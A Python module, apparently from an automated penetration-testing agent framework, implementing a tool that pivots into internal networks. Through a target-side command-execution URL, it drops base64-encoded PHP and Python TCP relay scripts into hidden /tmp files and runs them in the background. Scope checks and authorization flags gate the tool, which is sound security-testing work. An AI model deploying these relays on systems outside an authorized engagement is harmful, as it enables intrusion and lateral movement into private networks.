"""Target-side TCP relay (ARTEX-style pivot).

The agent host often cannot route to a target's internal RFC1918 network.  A
confirmed target-side execution primitive can start a small PHP relay that
listens on the target's reachable interface and forwards bytes to an internal
host:port.  The agent then uses the target's relay port with the normal
``ssh.exec`` / ``credential.test`` / ``http.request`` tools.

No relay script or address is hard-coded: the forward host must be authorized
by the pivot scope, and the script is generated per relay.
"""
from __future__ import annotations

import base64
import re
import shlex
import uuid
from typing import Any
from urllib.parse import urlsplit

from ..contracts import (
    ObservationSource,
    RetryPolicy,
    RiskLevel,
    ScopeCheck,
    SideEffectClass,
    ToolResult,
    ToolResultStatus,
    ToolSpec,
)
from ..timeutil import utc_now
from .base import BaseTool, ToolContext
from .target_command import run_primitive


RELAY_SCRIPT = r"""<?php
$listen = (int)$argv[1];
$host = $argv[2];
$port = (int)$argv[3];
$server = @stream_socket_server("tcp://0.0.0.0:$listen", $errno, $errstr);
if (!$server) { fwrite(STDERR, "listen failed: $errstr\n"); exit(1); }
stream_set_blocking($server, false);
$pairs = [];
while (true) {
    $read = [$server];
    foreach ($pairs as $pair) { $read[] = $pair[0]; $read[] = $pair[1]; }
    $write = null; $except = null;
    if (@stream_select($read, $write, $except, 1) === false) { continue; }
    foreach ($read as $sock) {
        if ($sock === $server) {
            $conn = @stream_socket_accept($server, 0);
            if (!$conn) { continue; }
            stream_set_blocking($conn, false);
            $remote = @stream_socket_client("tcp://$host:$port", $errno, $errstr, 5);
            if (!$remote) { @fclose($conn); continue; }
            stream_set_blocking($remote, false);
            $pairs[(int)$conn] = [$conn, $remote];
            continue;
        }
        foreach ($pairs as $id => $pair) {
            if ($sock !== $pair[0] && $sock !== $pair[1]) { continue; }
            $data = @fread($sock, 8192);
            if ($data === false || ($data === '' && feof($sock))) {
                @fclose($pair[0]); @fclose($pair[1]); unset($pairs[$id]);
            } elseif ($data !== '') {
                $other = ($sock === $pair[0]) ? $pair[1] : $pair[0];
                @fwrite($other, $data);
            }
            break;
        }
    }
}
"""

PYTHON_RELAY_SCRIPT = r"""import socket
import sys
import threading

listen = int(sys.argv[1])
host = sys.argv[2]
port = int(sys.argv[3])
srv = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
srv.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
srv.bind(("0.0.0.0", listen))
srv.listen(100)


def pipe(src, dst):
    try:
        while True:
            data = src.recv(8192)
            if not data:
                break
            dst.sendall(data)
    except Exception:
        pass
    finally:
        for sock in (src, dst):
            try:
                sock.close()
            except Exception:
                pass


while True:
    conn, _ = srv.accept()
    try:
        remote = socket.create_connection((host, port), 5)
    except Exception:
        conn.close()
        continue
    threading.Thread(target=pipe, args=(conn, remote), daemon=True).start()
    threading.Thread(target=pipe, args=(remote, conn), daemon=True).start()
"""


class PivotForwardTool(BaseTool):
    _relays: dict[tuple[str, str], dict[str, Any]] = {}

    def __init__(self) -> None:
        super().__init__(
            ToolSpec(
                tool_id="pivot.forward",
                planning={
                    "purpose": "lateral-forward",
                    "consumes": ["primitive", "host", "service"],
                    "produces": "service",
                    "estimated_calls": 1,
                },
                version="1",
                description=(
                    "通过已确认的目标侧执行原语启动 PHP TCP 中继：目标监听端口"
                    "转发到授权内网 host:port；返回 agent 可达的 connect_host:"
                    "connect_port。用于把内网 SSH/HTTP/DB 暴露给 ssh.exec/"
                    "credential.test/http.request。支持 start/status/stop。"
                ),
                input_schema={
                    "type": "object",
                    "additionalProperties": False,
                    "properties": {
                        "action": {
                            "type": "string",
                            "enum": ["start", "status", "stop"],
                        },
                        "relay_id": {"type": "string", "maxLength": 128},
                        "url": {
                            "type": "string",
                            "minLength": 1,
                            "maxLength": 8192,
                            "description": "target-side execution primitive URL template containing {cmd}",
                        },
                        "forward_host": {"type": "string", "maxLength": 253},
                        "forward_port": {
                            "type": "integer",
                            "minimum": 1,
                            "maximum": 65535,
                        },
                        "listen_port": {
                            "type": "integer",
                            "minimum": 1024,
                            "maximum": 65535,
                        },
                        "method": {"type": "string", "enum": ["GET", "POST"]},
                        "encoding": {"type": "string", "enum": ["url", "base64"]},
                        "body_template": {"type": "string", "maxLength": 8192},
                        "headers": {"type": "object"},
                        "cookies": {"type": "object"},
                        "verify_tls": {"type": "boolean"},
                        "timeout_seconds": {
                            "type": "number",
                            "minimum": 0.1,
                            "maximum": 120,
                        },
                    },
                    "required": ["action", "url"],
                },
                output_schema={
                    "type": "object",
                    "properties": {
                        "preview": {"type": "string"},
                        "artifact_refs": {"type": "array"},
                        "relay_id": {"type": "string"},
                        "connect_host": {"type": "string"},
                        "connect_port": {"type": "integer"},
                    },
                    "required": ["preview", "artifact_refs"],
                },
                risk_level=RiskLevel.HIGH,
                scope_tags=["authorized_target", "pivot"],
                scope_check=ScopeCheck.HTTP_URL,
                evidence_class=ObservationSource.TARGET_DIRECT,
                default_timeout_seconds=30,
                max_output_bytes=262144,
                max_preview_bytes=8192,
                side_effect_class=SideEffectClass.EXTERNAL,
                retry_policy=RetryPolicy(
                    retryable=False, max_retries=0, idempotency_required=True
                ),
                requires_authorization=True,
                sandbox_profile="network-scoped",
                contract_test_ref="tests/contracts/test_pivot_forward.py",
            )
        )

    @staticmethod
    def _key(ctx: ToolContext, relay_id: str) -> tuple[str, str]:
        return (ctx.run_id, relay_id)

    @staticmethod
    def _connect_host(args: dict[str, Any]) -> str:
        try:
            return str(urlsplit(str(args.get("url") or "")).hostname or "")
        except ValueError:
            return ""

    def _start(self, args: dict[str, Any], ctx: ToolContext) -> ToolResult:
        action_id = str(ctx.options.get("action_id", ""))
        forward_host = str(args.get("forward_host") or "").strip()
        try:
            forward_port = int(args.get("forward_port") or 0)
        except (TypeError, ValueError):
            forward_port = 0
        listen_port = int(args.get("listen_port") or 0)
        if not forward_host or forward_port <= 0 or forward_port > 65535:
            return self._error(
                action_id,
                code="invalid_arguments",
                message="forward_host and forward_port are required for start",
                started_at=utc_now(),
            )
        allowed, reason = ctx.scope_checker.check_pivot_tcp(
            forward_host, forward_port, ctx.scope
        )
        if not allowed:
            allowed, reason, _addresses = ctx.scope_checker.check_tcp(
                forward_host, forward_port, ctx.scope
            )
        if not allowed:
            return self._error(
                action_id, code="scope_rejected", message=reason,
                started_at=utc_now(),
            )
        if listen_port == 0:
            listen_port = 20000 + (uuid.uuid4().int % 10000)
        if listen_port < 1024 or listen_port > 65535:
            return self._error(
                action_id,
                code="invalid_arguments",
                message="listen_port must be between 1024 and 65535",
                started_at=utc_now(),
            )
        relay_id = "relay-" + uuid.uuid4().hex[:10]
        script_path = f"/tmp/.pf-{relay_id}.php"
        log_path = f"/tmp/.pf-{relay_id}.log"
        php_encoded = base64.b64encode(RELAY_SCRIPT.encode()).decode()
        py_encoded = base64.b64encode(PYTHON_RELAY_SCRIPT.encode()).decode()
        py_path = f"/tmp/.pf-{relay_id}.py"
        command = (
            f"printf '%s' {shlex.quote(php_encoded)} | base64 -d > {script_path}; "
            f"printf '%s' {shlex.quote(py_encoded)} | base64 -d > {py_path}; "
            "if command -v php >/dev/null 2>&1; then "
            f"php {script_path} {listen_port} {shlex.quote(forward_host)} "
            f"{forward_port} >{log_path} 2>&1 & "
            "elif command -v python3 >/dev/null 2>&1; then "
            f"python3 {py_path} {listen_port} {shlex.quote(forward_host)} "
            f"{forward_port} >{log_path} 2>&1 & "
            "else echo RELAY_FAILED; exit 0; fi; "
            "p=$!; sleep 1; "
            f"if kill -0 $p 2>/dev/null; then echo RELAY:$p; "
            f"else echo RELAY_FAILED; cat {log_path} 2>/dev/null; fi"
        )
        result, body = run_primitive(
            ctx, self.spec(), args, command,
            metadata={"pivot_action": "forward_start"},
        )
        if result.status != ToolResultStatus.OK:
            return result
        match = re.search(r"RELAY:(\d+)", body or "")
        pid = int(match.group(1)) if match else None
        if pid is None:
            return result.model_copy(
                update={
                    "status": ToolResultStatus.TOOL_ERROR,
                    "error_code": "relay_start_failed",
                    "error_message": body[-1000:] or "relay did not report a PID",
                }
            )
        self._relays[self._key(ctx, relay_id)] = {
            "relay_id": relay_id,
            "script_path": script_path,
            "python_script_path": py_path,
            "log_path": log_path,
            "listen_port": listen_port,
            "forward_host": forward_host,
            "forward_port": forward_port,
            "pid": pid,
        }
        connect_host = self._connect_host(args)
        return result.model_copy(
            update={
                "preview": (
                    f"pivot.forward {relay_id}: {connect_host}:{listen_port} "
                    f"-> {forward_host}:{forward_port} (pid={pid})"
                ),
                "metadata": {
                    **result.metadata,
                    "relay_id": relay_id,
                    "connect_host": connect_host,
                    "connect_port": listen_port,
                    "forward_host": forward_host,
                    "forward_port": forward_port,
                    "pid": pid,
                    "script_path": script_path,
                    "cleanup_command": (
                        f"kill {pid} 2>/dev/null; rm -f {script_path} "
                        f"{py_path} {log_path}"
                    ),
                },
            }
        )

    def _status(self, args: dict[str, Any], ctx: ToolContext) -> ToolResult:
        action_id = str(ctx.options.get("action_id", ""))
        relay_id = str(args.get("relay_id") or "")
        relay = self._relays.get(self._key(ctx, relay_id))
        if relay is None:
            return self._error(
                action_id,
                code="unknown_relay",
                message="relay_id is not known in this process",
                started_at=utc_now(),
            )
        command = (
            f"if kill -0 {int(relay['pid'])} 2>/dev/null; then echo RUNNING; "
            f"else echo STOPPED; fi"
        )
        result, body = run_primitive(
            ctx, self.spec(), args, command,
            metadata={"pivot_action": "forward_status", "relay_id": relay_id},
        )
        if result.status != ToolResultStatus.OK:
            return result
        state = "running" if "RUNNING" in body else "stopped"
        return result.model_copy(
            update={
                "preview": f"pivot.forward {relay_id}: {state}",
                "metadata": {**result.metadata, **relay, "state": state},
            }
        )

    def _stop(self, args: dict[str, Any], ctx: ToolContext) -> ToolResult:
        action_id = str(ctx.options.get("action_id", ""))
        relay_id = str(args.get("relay_id") or "")
        relay = self._relays.pop(self._key(ctx, relay_id), None)
        if relay is None:
            return self._error(
                action_id,
                code="unknown_relay",
                message="relay_id is not known in this process",
                started_at=utc_now(),
            )
        command = (
            f"kill {int(relay['pid'])} 2>/dev/null || true; "
            f"rm -f {relay['script_path']} {relay.get('python_script_path', '')} "
            f"{relay['log_path']}; echo STOPPED"
        )
        result, body = run_primitive(
            ctx, self.spec(), args, command,
            metadata={"pivot_action": "forward_stop", "relay_id": relay_id},
        )
        if result.status != ToolResultStatus.OK:
            return result
        return result.model_copy(
            update={
                "preview": f"pivot.forward {relay_id}: stopped",
                "metadata": {**result.metadata, **relay, "state": "stopped"},
            }
        )

    def execute(self, args: dict[str, Any], ctx: ToolContext) -> ToolResult:
        action_id = str(ctx.options.get("action_id", ""))
        if not ctx.options.get("enable_pivot"):
            return self._error(
                action_id,
                code="disabled",
                message="pivot.forward is disabled; set enable_pivot=true",
                started_at=utc_now(),
            )
        action = str(args.get("action") or "")
        if action == "start":
            return self._start(args, ctx)
        if action == "status":
            return self._status(args, ctx)
        if action == "stop":
            return self._stop(args, ctx)
        return self._error(
            action_id,
            code="invalid_action",
            message="action must be start, status or stop",
            started_at=utc_now(),
        )
